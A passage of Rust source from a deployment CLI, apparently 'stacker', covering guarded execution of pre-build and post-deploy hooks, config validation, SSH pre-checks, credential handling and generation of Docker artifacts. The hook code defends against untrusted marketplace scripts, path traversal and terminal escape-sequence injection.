        // it's just noise.
        if b == 0x07 {
            i += 1;
            continue;
        }
        if b != 0x1b {
            out.push(b as char);
            i += 1;
            continue;
        }
        // We're on ESC. Peek the next byte to classify.
        let next = bytes.get(i + 1).copied();
        match next {
            // CSI: ESC [ params final. Final byte is 0x40..=0x7E,
            // preceded by any number of params/intermediate bytes.
            Some(b'[') => {
                let mut j = i + 2;
                while j < bytes.len() {
                    let c = bytes[j];
                    if (0x40..=0x7E).contains(&c) {
                        j += 1; // consume the final byte
                        break;
                    }
                    j += 1;
                }
                i = j;
            }
            // OSC: ESC ] payload (BEL | ESC \). We already strip BEL
            // above, so we just scan until either BEL, ST (ESC \), or
            // end of input.
            Some(b']') => {
                let mut j = i + 2;
                while j < bytes.len() {
                    let c = bytes[j];
                    if c == 0x07 {
                        j += 1;
                        break;
                    }
                    if c == 0x1b && bytes.get(j + 1) == Some(&b'\\') {
                        j += 2;
                        break;
                    }
                    j += 1;
                }
                i = j;
            }
            // Two-byte ESC + intermediate (` ` through `/`) sequences,
            // and ESC + single "F" final (`0`–`~`). Consume both.
            Some(_) => {
                i += 2;
            }
            None => {
                // Lonely ESC at end of input — drop.
                i += 1;
            }
        }
    }
    out
}

fn run_hook(
    executor: &dyn CommandExecutor,
    project_dir: &Path,
    hook: &Option<PathBuf>,
    hook_name: &str,
    policy: HookPolicy,
    origin_trusted: bool,
) -> Result<(), CliError> {
    if let Some(script) = hook {
        // Policy guard 1: --no-hooks skips every hook unconditionally.
        if policy.no_hooks {
            eprintln!("  Hook ({}) skipped (--no-hooks)", hook_name);
            return Ok(());
        }

        // Policy guard 2: marketplace-generated configs require an
        // explicit --allow-untrusted-hooks opt-in. This is the C4
        // defence: after `stacker install <template>` writes a
        // stacker.yml with a hooks: block, running `stacker deploy` on
        // that file must NOT execute hooks silently just because the
        // user typed the deploy command.
        if !origin_trusted && !policy.allow_untrusted {
            return Err(CliError::HookRejected {
                hook_name: hook_name.to_string(),
                reason: format!(
                    "this stacker.yml was generated by the marketplace and has not been \
                     marked trusted. Review the hook script, then either remove the '{}' \
                     marker line from the top of stacker.yml, or re-run with \
                     --allow-untrusted-hooks. Use --no-hooks to skip all hooks.",
                    crate::cli::config_parser::MARKETPLACE_ORIGIN_MARKER,
                ),
            });
        }

        let script_path = if script.is_absolute() {
            script.clone()
        } else {
            project_dir.join(script)
        };
        if !script_path.exists() {
            return Err(CliError::HookRejected {
                hook_name: hook_name.to_string(),
                reason: format!("script not found: {}", script_path.display()),
            });
        }

        // Security: canonicalize the resolved path and reject traversal outside project_dir
        let canonical = script_path
            .canonicalize()
            .map_err(|e| CliError::HookRejected {
                hook_name: hook_name.to_string(),
                reason: format!(
                    "cannot canonicalize hook path '{}': {}",
                    script_path.display(),
                    e
                ),
            })?;
        let project_canonical = project_dir
            .canonicalize()
            .unwrap_or_else(|_| project_dir.to_path_buf());
        if !canonical.starts_with(&project_canonical) {
            return Err(CliError::HookRejected {
                hook_name: hook_name.to_string(),
                reason: format!(
                    "path '{}' resolves outside the project directory",
                    script_path.display()
                ),
            });
        }

        eprintln!("  Hook ({}) running: {}", hook_name, canonical.display());

        // Security: validate script content for malicious patterns (L3: cap size at 1 MB)
        let script_content = std::fs::read(&script_path)
            .ok()
            .filter(|b| b.len() <= 1_048_576)
            .and_then(|b| String::from_utf8(b).ok());
        match script_content {
            Some(content) => {
                let validation = validate_shell_scripts(&[(hook_name, &content)]);
                if !validation.passed {
                    let critical: Vec<&str> = validation
                        .details
                        .iter()
                        .filter(|d| d.starts_with("[CRITICAL]"))
                        .map(|s| s.as_str())
                        .collect();
                    if !critical.is_empty() {
                        return Err(CliError::HookRejected {
                            hook_name: hook_name.to_string(),
                            reason: format!(
                                "rejected by security validation:\n  {}",
                                critical.join("\n  ")
                            ),
                        });
                    }
                    for warning in validation
                        .details
                        .iter()
                        .filter(|d| d.starts_with("[WARNING]"))
                    {
                        eprintln!("  [WARN] Hook '{}': {}", hook_name, warning);
                    }
                }
            }
            None => {
                eprintln!(
                    "  [WARN] Could not read (or too large) '{}' for validation",
                    script_path.display()
                );
            }
        }

        let script_str = canonical.to_string_lossy().to_string();
        let output =
            executor.execute_with_timeout("sh", &[&script_str], HOOK_TIMEOUT, Some(project_dir))?;

        // Phase 8 defence (audit M4 + M5): a hostile hook can dump
        // gigabytes of stdout to OOM the CLI, or emit ANSI escape
        // sequences to clear the terminal / fake a prompt / set the
        // window title. Sanitize both channels before they touch the
        // user's terminal. The size cap is enforced string-level here;
        // the pipe-level cap is a job for ShellExecutor's spawn code.
        if !output.stdout.is_empty() {
            println!("{}", sanitize_hook_output(&output.stdout));
        }
        if !output.stderr.is_empty() {
            eprintln!("{}", sanitize_hook_output(&output.stderr));
        }
        if !output.success() {
            return Err(CliError::DeployFailed {
                target: crate::cli::config_parser::DeployTarget::Local,
                reason: format!(
                    "Hook '{}' failed: {}",
                    hook_name,
                    sanitize_hook_output(output.stderr.trim())
                ),
            });
        }
        eprintln!("  Hook ({}) completed", hook_name);
    }
    Ok(())
}

/// Core deploy logic, extracted for testability.
///
/// Takes injectable `CommandExecutor` so tests can mock shell calls.
///
/// Uses `HookPolicy::default()` — hooks are allowed for user-authored
/// configs and refused for marketplace-generated ones. Use
/// [`run_deploy_with_policy`] to override.
#[allow(clippy::too_many_arguments)]
pub fn run_deploy(
    project_dir: &Path,
    config_file: Option<&str>,
    target_override: Option<&str>,
    dry_run: bool,
    force_rebuild: bool,
    force_new: bool,
    executor: &dyn CommandExecutor,
    remote_overrides: &RemoteDeployOverrides,
    runtime: &str,
) -> Result<DeployResult, CliError> {
    run_deploy_with_policy(
        project_dir,
        config_file,
        target_override,
        dry_run,
        force_rebuild,
        force_new,
        executor,
        remote_overrides,
        runtime,
        HookPolicy::default(),
    )
}

/// Like [`run_deploy`] but with an explicit [`HookPolicy`]. This is the
/// hook-safe entry point used by the CLI when the user passes
/// `--no-hooks` or `--allow-untrusted-hooks`.
#[allow(clippy::too_many_arguments)]
pub fn run_deploy_with_policy(
    project_dir: &Path,
    config_file: Option<&str>,
    target_override: Option<&str>,
    dry_run: bool,
    force_rebuild: bool,
    force_new: bool,
    executor: &dyn CommandExecutor,
    remote_overrides: &RemoteDeployOverrides,
    runtime: &str,
    hook_policy: HookPolicy,
) -> Result<DeployResult, CliError> {
    run_deploy_for_environment_with_policy(
        project_dir,
        config_file,
        target_override,
        None,
        dry_run,
        force_rebuild,
        force_new,
        executor,
        remote_overrides,
        runtime,
        hook_policy,
        StepSelection::all(),
    )
}

#[allow(clippy::too_many_arguments)]
pub fn run_deploy_for_environment(
    project_dir: &Path,
    config_file: Option<&str>,
    target_override: Option<&str>,
    environment_override: Option<&str>,
    dry_run: bool,
    force_rebuild: bool,
    force_new: bool,
    executor: &dyn CommandExecutor,
    remote_overrides: &RemoteDeployOverrides,
    runtime: &str,
) -> Result<DeployResult, CliError> {
    run_deploy_for_environment_with_policy(
        project_dir,
        config_file,
        target_override,
        environment_override,
        dry_run,
        force_rebuild,
        force_new,
        executor,
        remote_overrides,
        runtime,
        HookPolicy::default(),
        StepSelection::all(),
    )
}

#[allow(clippy::too_many_arguments)]
pub fn run_deploy_for_environment_with_policy(
    project_dir: &Path,
    config_file: Option<&str>,
    target_override: Option<&str>,
    environment_override: Option<&str>,
    dry_run: bool,
    force_rebuild: bool,
    force_new: bool,
    executor: &dyn CommandExecutor,
    remote_overrides: &RemoteDeployOverrides,
    runtime: &str,
    hook_policy: HookPolicy,
    steps: StepSelection,
) -> Result<DeployResult, CliError> {
    let cred_manager = CredentialsManager::with_default_store();
    run_deploy_with_credentials_manager(
        project_dir,
        config_file,
        target_override,
        environment_override,
        dry_run,
        force_rebuild,
        force_new,
        executor,
        remote_overrides,
        runtime,
        &cred_manager,
        hook_policy,
        steps,
    )
}

/// True when `host` is still a literal, unresolved `${VAR}` placeholder.
///
/// `StackerConfig::from_file_for_target` intentionally leaves `deploy.server`
/// unresolved for a cloud deploy (its env vars aren't required — GH #239).
/// Any code that inspects `deploy.server.host` for a cloud-target deploy
/// must check this first: `is_private_host` would otherwise misclassify the
/// template string itself as a private/intranet host (it contains no '.')
/// and silently switch the deploy target based on garbage.
fn host_is_unresolved_placeholder(host: &str) -> bool {
    host.contains("${") && host.contains('}')
}

#[allow(clippy::too_many_arguments)]
fn run_deploy_with_credentials_manager<S: CredentialStore>(
    project_dir: &Path,
    config_file: Option<&str>,
    target_override: Option<&str>,
    environment_override: Option<&str>,
    dry_run: bool,
    force_rebuild: bool,
    force_new: bool,
    executor: &dyn CommandExecutor,
    remote_overrides: &RemoteDeployOverrides,
    runtime: &str,
    cred_manager: &CredentialsManager<S>,
    hook_policy: HookPolicy,
    steps: StepSelection,
) -> Result<DeployResult, CliError> {
    // The step the pipeline is currently executing. On failure it tells the
    // operator exactly where the run stopped and how to continue — the error
    // chain itself does not carry the step name (the `.context()` wrapper in
    // config rendering swallows it, BUGS.md #56).
    let current_step = std::cell::Cell::new(DeployStep::Validate);
    let result = run_deploy_steps_inner(
        &current_step,
        project_dir,
        config_file,
        target_override,
        environment_override,
        dry_run,
        force_rebuild,
        force_new,
        executor,
        remote_overrides,
        runtime,
        cred_manager,
        hook_policy,
        steps,
    );
    if result.is_err() {
        let step = current_step.get();
        eprintln!(
            "\n  ✗ deploy failed at step '{}' — continue with: stacker deploy --from {}",
            step.as_str(),
            step.as_str()
        );
    }
    result
}

#[allow(clippy::too_many_arguments)]
fn run_deploy_steps_inner<S: CredentialStore>(
    current_step: &std::cell::Cell<DeployStep>,
    project_dir: &Path,
    config_file: Option<&str>,
    target_override: Option<&str>,
    environment_override: Option<&str>,
    dry_run: bool,
    force_rebuild: bool,
    force_new: bool,
    executor: &dyn CommandExecutor,
    remote_overrides: &RemoteDeployOverrides,
    runtime: &str,
    cred_manager: &CredentialsManager<S>,
    hook_policy: HookPolicy,
    steps: StepSelection,
) -> Result<DeployResult, CliError> {
    // 1. Load config
    let config_path = match config_file {
        Some(f) => project_dir.join(f),
        None => project_dir.join(DEFAULT_CONFIG_FILE),
    };

    let parsed_config = StackerConfig::from_file_for_target(&config_path, target_override)?;

    // Refuse to deploy a config with blocking errors.
    //
    // `stacker config validate` reported these, but deploy never consulted
    // them, so an invalid value still provisioned a server and only failed on
    // the target host — e.g. an out-of-range `app.ports` entry surfacing as
    // docker compose's "invalid containerPort: 133342" after the whole
    // Ansible run. Failing here costs nothing; failing there costs a server.
    //
    // Validated before `with_resolved_deploy_target` so this agrees exactly
    // with what `stacker config validate` reports. Resolving the target first
    // can collapse a dual server+cloud `deploy:` block in a way that trips
    // E001 on a config validate calls clean.
    //
    // E001 (cloud section missing) and E002 (server section missing) are
    // deferred past their hydration steps below: `--key`/saved-credential
    // selection (step 3b) can supply `deploy.cloud`, and `--server-*`
    // overrides plus the deployment lock (step 2) can supply
    // `deploy.server` — gating before them made those paths unreachable
    // dead code. E002 is checked right after server hydration, before any
    // SSH check or login; E001 after cloud credential hydration, before any
    // provisioning. Both fail exactly as `stacker config validate` reports.
    let semantics = parsed_config.validate_semantics();
    let find_issue = |code: &str| {
        semantics
            .iter()
            .find(|issue| issue.severity == Severity::Error && issue.code == code)
            .map(|issue| issue.to_string())
    };
    let deferred_cloud_issue = find_issue("E001");
    let deferred_server_issue = find_issue("E002");
    let blocking: Vec<String> = semantics
        .iter()
        .filter(|issue| {
            issue.severity == Severity::Error && issue.code != "E001" && issue.code != "E002"
        })
        .map(|issue| issue.to_string())
        .collect();
    if !blocking.is_empty() {
        return Err(CliError::ConfigValidation(format!(
            "stacker.yml has {} blocking issue(s):\n  - {}\n\nFix these, or run `stacker config validate` for the full report.",
            blocking.len(),
            blocking.join("\n  - ")
        )));
    }

    let mut config = parsed_config.with_resolved_deploy_target(target_override)?;
    let selected_environment = if let Some((environment, environment_config)) =
        config.resolve_environment_config(environment_override)?
    {
        config.deploy.environment = Some(environment.clone());
        if let Some(compose_file) = environment_config.compose_file {
            config.deploy.compose_file = Some(compose_file);
        }
        if let Some(env_file) = environment_config.env_file {
            config.env_file = Some(env_file);
        }
        Some(environment)
    } else {
        None
    };
    ensure_env_file_if_needed(&config, project_dir)?;

    // 2. Resolve deploy target/profile (flag > config default)
    let mut deploy_target = config.deploy.target;
    // CLI --server-* flags take precedence, then fall back to the lockfile.
    hydrate_server_deploy_config_from_cli_overrides(&mut config, remote_overrides);
    hydrate_server_deploy_config_from_lock(project_dir, &mut config, deploy_target)?;

    // 2a. Deferred E002: the server section must be present by now.
    // `--server-*` overrides and the deployment lock have both had their
    // chance to supply `deploy.server`; if it's still absent, fail exactly
    // as `stacker config validate` reports — before any SSH check or login.
    if let Some(issue) = &deferred_server_issue {
        if config.deploy.server.is_none() {
            return Err(CliError::ConfigValidation(format!(
                "stacker.yml has 1 blocking issue(s):\n  - {}\n\nFix these, or run `stacker config validate` for the full report.",
                issue
            )));
        }
    }

    // 2b. Server pre-check: when target is Cloud but deploy.server section
    //     is defined with a host, try SSH connectivity first.
    //     If the server is reachable, automatically switch to Server target.
    //     If not, show diagnostics and abort so the user can fix or remove the section.
    //     Skipped when --force-new is set (user explicitly wants a fresh cloud provision).
    //     When a lockfile exists, auto-inject the server name so the API reuses the server.
    let mut lock_server_name: Option<String> = None;
    if deploy_target == DeployTarget::Cloud && !force_new {
        if let Some(ref server_cfg) = config.deploy.server {
            if host_is_unresolved_placeholder(&server_cfg.host) {
                // fall through — cloud target stays as-is
            } else if crate::helpers::ip::is_private_host(&server_cfg.host) {
                // Private/intranet host — skip SSH check and switch to Server target.
                // The russh client cannot reliably reach intranet IPs from the CLI's
                // routing stack (EHOSTUNREACH), but the local SSH binary can. Trust
                // the config and proceed.
                eprintln!(
                    "  Found deploy.server section (host={}). Intranet address — skipping SSH pre-check.",
                    server_cfg.host
                );
                eprintln!("  Switching deploy target from 'cloud' → 'server' (intranet server).");
                deploy_target = DeployTarget::Server;
            } else {
                eprintln!(
                    "  Found deploy.server section (host={}). Checking SSH connectivity...",
                    server_cfg.host
                );

                match try_ssh_server_check(server_cfg) {
                    Some(check) if check.connected && check.authenticated => {
                        eprintln!(
                            "  ✓ Server {} is reachable ({})",
                            server_cfg.host,
                            check.summary()
                        );

                        if !check.docker_installed {
                            eprintln!("  ⚠ Docker is NOT installed on the server.");
                            eprintln!(
                                "    Continuing anyway — the setup/bootstrap role is expected to install Docker."
                            );
                        }

                        eprintln!(
                        "  Switching deploy target from 'cloud' → 'server' (using existing server)"
                    );
                        deploy_target = DeployTarget::Server;
                    }
                    Some(check) => {
                        // Server defined but not reachable — abort with helpful hints
                        print_server_unreachable_hint(server_cfg, &check);
                        return Err(CliError::DeployFailed {
                        target: DeployTarget::Cloud,
                        reason: format!(
                            "deploy.server section defines host {} but the server is not reachable: {}. \
                             Fix the connection or remove the 'server' section to provision a new cloud server.",
                            server_cfg.host,
                            check.error.as_deref().unwrap_or("unknown error")
                        ),
                    });
                    }
                    None => {
                        // Could not perform SSH check (missing key, etc.) — warn and abort
                        eprintln!("  ⚠ Could not verify server connectivity (see above).");
                        eprintln!("    Remove the 'server' section from stacker.yml to provision a new cloud server,");
                        eprintln!("    or fix the SSH key configuration and retry.");
                        return Err(CliError::DeployFailed {
                        target: DeployTarget::Cloud,
                        reason: format!(
                            "deploy.server section defines host {} but SSH connectivity check could not be performed. \
                             Fix the SSH key or remove the 'server' section to provision a new cloud server.",
                            server_cfg.host
                        ),
                    });
                    }
                }
            }
        } else if DeploymentLock::exists_for_target(project_dir, "cloud")
            || DeploymentLock::exists(project_dir)
        {
            // No deploy.server in config, but a lockfile exists from a prior deploy.
            // Auto-inject the server name so the cloud deploy API reuses the same server.
            if let Ok(Some(lock)) = DeploymentLock::load_for_target(project_dir, "cloud") {
                if let Some(ref name) = lock.server_name {
                    eprintln!(
                        "  ℹ Found previous cloud deployment (server='{}') — reusing server",
                        name
                    );
                    eprintln!("    To provision a new server instead: stacker deploy --force-new");
                    lock_server_name = Some(name.clone());
                } else if let Some(ref ip) = lock.server_ip {
                    if ip != "127.0.0.1" {
                        eprintln!(
                            "  ℹ Found previous deployment to {} (from deployment lock)",
                            ip
                        );
                        eprintln!(
                            "    Server name unknown — cannot auto-reuse. Run: stacker config lock"
                        );
                        eprintln!(
                            "    To provision a new server instead:   stacker deploy --force-new"
                        );
                    }
                }
            }
        }
    }

    // Step selection (--only / --from): config load and target resolution
    // above are structural prerequisites; everything below is gated on the
    // selected steps. `need_artifacts` covers the artifact/deploy-context
    // build that both `generate` and `deploy` consume.
    let run_validate = steps.runs(DeployStep::Validate);
    let run_generate = steps.runs(DeployStep::Generate);
    let run_pre_build = steps.runs(DeployStep::PreBuild);
    let run_deploy_step = steps.runs(DeployStep::Deploy);
    let run_post_deploy = steps.runs(DeployStep::PostDeploy);
    let need_artifacts = run_generate || run_deploy_step;
    // Credentials are deploy input — fetched for `validate` and `deploy`.
    let need_credentials = run_validate || run_deploy_step;

    // Resume-progress checkpointing (the lock's StepProgress slot). The lock
    // only exists after the first successful deploy — until then the writes
    // are no-ops by design. `step_started` records the *previous* step so a
    // failure (or a kill mid-step) leaves "resume from the failed step";
    // `step_completed` records the step itself.
    let lock_target = format!("{:?}", deploy_target).to_lowercase();
    let fingerprint =
        crate::cli::deployment_lock::input_fingerprint(&config_path, project_dir, &config);
    let record_progress = |step: &str| {
        if !dry_run {
            // Bookkeeping must never fail the deploy.
            let _ = crate::cli::deployment_lock::DeploymentLock::record_step_progress(
                project_dir,
                &lock_target,
                &fingerprint,
                step,
            );
        }
    };
    let step_started = |step: DeployStep| {
        current_step.set(step);
        if let Some(prev) = step.prev() {
            record_progress(prev.as_str());
        }
    };
    let step_completed = |step: DeployStep| {
        record_progress(step.as_str());
    };

    // Hook-only selection (e.g. `--only pre-build`): hooks run locally
    // against the project directory and need nothing else — in particular
    // no login and no SSH pre-check.
    if !need_artifacts && !run_validate {
        let origin_trusted = config.is_trusted();
        if !dry_run && run_pre_build {
            step_started(DeployStep::PreBuild);
            run_hook(
                executor,
                project_dir,
                &config.hooks.pre_build,
                "pre_build",
                hook_policy,
                origin_trusted,
            )?;
            step_completed(DeployStep::PreBuild);
        }
        if !dry_run && run_post_deploy {
            step_started(DeployStep::PostDeploy);
            run_hook(
                executor,
                project_dir,
                &config.hooks.post_deploy,
                "post_deploy",
                hook_policy,
                origin_trusted,
            )?;
            step_completed(DeployStep::PostDeploy);
        }
        return Ok(DeployResult {
            target: deploy_target,
            message: "Selected step(s) completed (generate/deploy not selected)".to_string(),
            server_ip: None,
            deployment_id: None,
            project_id: None,
            server_name: None,
        });
    }

    if run_validate {
        step_started(DeployStep::Validate);
    } else if run_deploy_step {
        // Phase 3–4 below are deploy prerequisites in this selection.
        current_step.set(DeployStep::Deploy);
    }

    // 3. Cloud/server prerequisites — verify login and keep credentials for later use.
    let cloud_creds: Option<StoredCredentials> = if need_credentials
        && matches!(deploy_target, DeployTarget::Cloud | DeployTarget::Server)
    {
        let purpose = if deploy_target == DeployTarget::Cloud {
            "cloud deploy"
        } else {
            "server deploy"
        };
        if dry_run && deploy_target == DeployTarget::Server {
            // A server dry run never talks to the Stacker API: the SSH
            // pre-check below is local, and `ServerDeploy::deploy` returns
            // its preview before it loads credentials. So login is optional
            // here — use a valid token when there is one, continue without
            // it otherwise. Cloud dry runs still require login: step 3b and
            // the cloud plan call the API.
            match cred_manager.require_valid_token(purpose) {
                Ok(creds) => Some(creds),
                Err(CliError::LoginRequired { .. }) | Err(CliError::TokenExpired) => None,
                Err(other) => return Err(other),
            }
        } else {
            Some(cred_manager.require_valid_token(purpose)?)
        }
    } else {
        None
    };

    if deploy_target == DeployTarget::Cloud {
        if let Some(creds) = cloud_creds.as_ref() {
            apply_cloud_cli_override(&mut config, remote_overrides, creds)?;
        }
    }

    // The SSH pre-check is part of `validate` — a step selection that skips
    // validation must not redo the network probe on a re-deploy.
    if run_validate && deploy_target == DeployTarget::Server {
        if let Some(ref server_cfg) = config.deploy.server {
            if crate::helpers::ip::is_private_host(&server_cfg.host) {
                // Intranet / private-IP servers are not reachable from the cloud,
                // so the russh pre-check will always fail (EHOSTUNREACH on the CLI
                // machine's routing stack may differ from the system SSH). Skip it
                // and proceed directly — the user configured this server themselves.
                eprintln!(
                    "  Skipping SSH pre-check for intranet server {} (private address).",
                    server_cfg.host
                );
            } else {
                eprintln!(
                    "  Validating SSH connectivity to {} before bootstrap deploy...",
                    server_cfg.host
                );

                match try_ssh_server_check(server_cfg) {
                    Some(check) if check.connected && check.authenticated => {
                        eprintln!(
                            "  ✓ Server {} is reachable ({})",
                            server_cfg.host,
                            check.summary()
                        );

                        if !check.docker_installed {
                            eprintln!("  ⚠ Docker is NOT installed on {}.", server_cfg.host);
                            eprintln!(
                                "    Continuing anyway — the setup/bootstrap role is expected to install Docker."
                            );
                        }
                    }
                    Some(check) => {
                        print_server_unreachable_hint(server_cfg, &check);
                        return Err(CliError::DeployFailed {
                            target: DeployTarget::Server,
                            reason: format!(
                                "Failed to connect to {} over SSH: {}",
                                server_cfg.host,
                                check.error.as_deref().unwrap_or("unknown error")
                            ),
                        });
                    }
                    None => {
                        return Err(CliError::DeployFailed {
                            target: DeployTarget::Server,
                            reason: format!(
                                "Could not verify SSH connectivity to {}. Check deploy.server.ssh_key and retry.",
                                server_cfg.host
                            ),
                        });
                    }
                }
            }
        }
    }

    // 3b. If cloud target but no cloud section in stacker.yml, prompt to select a saved credential.
    // (validate-only concern: the selection is persisted to stacker.yml on the
    // first run, so later `--from deploy` re-runs skip the prompt.)
    if run_validate && deploy_target == DeployTarget::Cloud && config.deploy.cloud.is_none() {
        let creds = cloud_creds
            .as_ref()
            .expect("cloud_creds should be set when deploy_target is Cloud (verified in step 3)");
        let access_token = &creds.access_token;
        let base_url = active_stacker_base_url(creds);

        match prompt_select_cloud(&base_url, access_token)? {
            Some(cloud_info) => {
                eprintln!(
                    "  Selected cloud credential: {} (id={}, provider={})",
                    cloud_info.name, cloud_info.id, cloud_info.provider
                );

                // Apply the selected cloud to the in-memory config.
                config.deploy.target = DeployTarget::Cloud;
                config.deploy.cloud = Some(cloud_config_from_info(&cloud_info)?);

                // Persist the selection to stacker.yml so subsequent deploys
                // do not prompt again.
                if config_path.exists() {
                    let yaml = serde_yaml::to_string(&config).map_err(|e| {
                        CliError::ConfigValidation(format!(
                            "Failed to serialize updated config: {}",
                            e
                        ))
                    })?;
                    std::fs::write(&config_path, yaml)?;
                    eprintln!(
                        "  ✓ Updated {} with deploy.cloud.key={}",
                        config_path.display(),
                        cloud_info.name
                    );
                }
            }
            None => {
                // User chose "Connect a new cloud provider"
                eprintln!();
                eprintln!("  To connect a new cloud provider, export your API token and redeploy:");
                eprintln!(
                    "    Hetzner:      {}",
                    cloud_env::provider_cli_example("htz")
                );
                eprintln!(
                    "    DigitalOcean: {}",
                    cloud_env::provider_cli_example("do")
                );
                eprintln!(
                    "    Linode:       {}",
                    cloud_env::provider_cli_example("lo")
                );
                eprintln!(
                    "    Vultr:        {}",
                    cloud_env::provider_cli_example("vu")
                );
                eprintln!(
                    "    AWS:          {}",
                    cloud_env::provider_cli_example("aws")
                );
                eprintln!();
                eprintln!("  Or configure manually with: stacker config setup cloud");
                eprintln!();
                return Err(CliError::CloudProviderMissing);
            }
        }
    }

    // 3c. Deferred E001: the cloud section must be present by now.
    //
    // Everything that could legitimately supply `deploy.cloud` has run —
    // `--key`/`--cloud-key` override (step 3) and the step-3b credential
    // prompt — so a config still missing it fails exactly as
    // `stacker config validate` reports, still before any provisioning.
    if need_credentials && config.deploy.cloud.is_none() {
        if let Some(issue) = &deferred_cloud_issue {
            return Err(CliError::ConfigValidation(format!(
                "stacker.yml has 1 blocking issue(s):\n  - {}\n\nFix these, or run `stacker config validate` for the full report.",
                issue
            )));
        }
    }

    // 4. Validate via strategy
    let strategy = strategy_for(&deploy_target);
    if run_validate {
        strategy.validate(&config)?;
        step_completed(DeployStep::Validate);
    }

    // Validate-only selection (`--only validate`): stop before any artifact
    // or deploy work.
    if !need_artifacts {
        return Ok(DeployResult {
            target: deploy_target,
            message: "Selected step(s) completed (generate/deploy not selected)".to_string(),
            server_ip: None,
            deployment_id: None,
            project_id: None,
            server_name: None,
        });
    }

    if run_generate {
        step_started(DeployStep::Generate);
    } else {
        // The artifact/context build below is deploy preparation.
        current_step.set(DeployStep::Deploy);
    }

    // 5. Generate artifacts into .stacker/
    let output_dir = project_dir.join(OUTPUT_DIR);
    std::fs::create_dir_all(&output_dir)?;

    // 5a. Dockerfile
    let needs_dockerfile = config.app.image.is_none() && config.app.dockerfile.is_none();
    let dockerfile_path = output_dir.join("Dockerfile");

    if needs_dockerfile {
        if run_generate && (force_rebuild || !dockerfile_path.exists()) {
            let builder = DockerfileBuilder::for_project(&project_dir, config.app.app_type);
            builder.write_to(&dockerfile_path, force_rebuild)?;
        } else if !run_generate && !dockerfile_path.exists() {
            return Err(CliError::ConfigValidation(format!(
                "{}/Dockerfile is missing — run `stacker deploy --only generate` first",
                OUTPUT_DIR
            )));
        } else {
            eprintln!(
                "  Using existing {}/Dockerfile (use --force-rebuild to regenerate)",
                OUTPUT_DIR
            );
        }
    }

    // 5b. docker-compose.yml
    let (compose_path, compose_is_user_supplied) =
        if let Some(ref existing) = config.deploy.compose_file {
            let configured_path = project_dir.join(existing);
            if configured_path.exists() {
                (configured_path, true)
            } else {
                let generated_fallback = output_dir.join("docker-compose.yml");
                if generated_fallback.exists() {
                    eprintln!(
                        "  Configured compose file not found: {}. Falling back to {}",
                        configured_path.display(),
                        generated_fallback.display()
                    );
                    (generated_fallback, false)
                } else {
                    return Err(CliError::ConfigValidation(format!(
                        "Compose file not found: {}",
                        configured_path.display()
                    )));
                }
            }
        } else {
            let compose_out = output_dir.join("docker-compose.yml");
            let compose_is_stale = generated_compose_is_stale(&config_path, &compose_out);
            if compose_is_stale && !force_rebuild && run_generate {
                eprintln!(
                    "  {} changed since {}/docker-compose.yml was generated — regenerating",
                    config_path.display(),
                    OUTPUT_DIR
                );
            }
            if !run_generate && !compose_out.exists() {
                return Err(CliError::ConfigValidation(format!(
                    "{} is missing — run `stacker deploy --only generate` first",
                    compose_out.display()
                )));
            }
            if run_generate && (force_rebuild || !compose_out.exists() || compose_is_stale) {
                let compose = ComposeDefinition::try_from(&config)?;
                // `write_to` refuses to clobber an existing file unless told to,
                // so a staleness-driven regeneration must opt in explicitly.
                // Parameterize secret env vars: replace literal values with
                // `${VAR}` references so the compose file never contains the
                // author's secrets.  Docker Compose resolves them from the
                // co-located `.env` file at runtime.
                let rendered = compose.render();
                let env_keys = compose_env_keys(&config);
                let aliases = env_reference_aliases_for(&config_path);
                let parameterized =
                    crate::cli::generator::compose::parameterize_compose_env_vars_with_aliases(
                        &rendered, &env_keys, &aliases,
                    );
                if force_rebuild || compose_is_stale || !compose_out.exists() {
                    std::fs::write(&compose_out, &parameterized)?;
                }
                // The synthesized caddy/nginx proxy service mounts a config file
                // (./Caddyfile, ./nginx/conf.d) from the compose directory. For
                // local/server deploys the tfa proxy role does NOT run, so the
                // CLI must render that file itself — otherwise Docker bind-mounts
                // a nonexistent path (creating an empty directory) and the proxy
                // serves nothing. Cloud deploys strip this service and let the
                // role render it remotely, so the generated file is simply unused
                // there. Idempotent-friendly: regenerated alongside the compose.
                write_local_proxy_config(&config, &output_dir)?;
            } else {
                if compose_is_stale && !run_generate {
                    eprintln!(
                        "  ⚠ {}/docker-compose.yml is stale ({} changed) — skipped: \
                         run `stacker deploy --only generate` to refresh",
                        OUTPUT_DIR,
                        config_path.display()
                    );
                }
                eprintln!(
                    "  Using existing {}/docker-compose.yml (use --force-rebuild to regenerate)",
                    OUTPUT_DIR
                );
            }
            (compose_out, false)
        };

    // Parameterize an existing generated compose file as well. This prevents
    // a previously rendered file with literal secrets from bypassing the
    // protection merely because it was considered up to date.
    if !compose_is_user_supplied {
        let env_keys = compose_env_keys(&config);
        if !env_keys.is_empty() {
            let aliases = env_reference_aliases_for(&config_path);
            let content = std::fs::read_to_string(&compose_path)?;
            let parameterized =
                crate::cli::generator::compose::parameterize_compose_env_vars_with_aliases(
                    &content, &env_keys, &aliases,
                );
            if parameterized != content {
                std::fs::write(&compose_path, parameterized)?;
            }
        }
    }

    normalize_generated_compose_paths(
        &compose_path,
        deploy_target,
        config.app.dockerfile.as_deref(),
    )?;
    validate_compose_for_deploy(&compose_path)?;
    reject_build_sections_for_cloud(
        &compose_path,
        deploy_target,
        compose_is_user_supplied,
        config.project.identity.as_deref().unwrap_or(&config.name),
    )?;
    if compose_is_user_supplied {
        validate_cross_source_port_collisions(&config, &compose_path)?;
    }
    ensure_compose_env_files_if_needed(&compose_path, project_dir)?;
    let image_env = build_image_env_lookup(project_dir, &config)?;
    merge_compose_public_ports_into_app_config(&mut config, &compose_path, &image_env)?;
    if matches!(deploy_target, DeployTarget::Cloud | DeployTarget::Server) {
        print_registry_auth_guidance_if_needed(&compose_path, &config, &image_env)?;
    }
    let required_image_platform = required_image_platform_for_deploy_target(&deploy_target);
    if !dry_run {
        validate_compose_images_for_deploy(
            &compose_path,
            config.deploy.registry.as_ref(),
            &image_env,
            required_image_platform.as_ref(),
        )?;
    }

    // 5b.1 Surface build source paths to avoid confusion.
    if let Some(image) = &config.app.image {
        eprintln!(
            "  App image source: image={} (no local Dockerfile build)",
            image
        );
    } else if let Some(build_src) = compose_app_build_source(&compose_path) {
        eprintln!("  App build source: {}", build_src);
    } else if let Some(dockerfile) = &config.app.dockerfile {
        let dockerfile_display = if dockerfile.is_absolute() {
            dockerfile.display().to_string()
        } else {
            project_dir.join(dockerfile).display().to_string()
        };
        eprintln!("  App build source: Dockerfile={}", dockerfile_display);
    } else {
        eprintln!(
            "  App build source: Dockerfile={}",
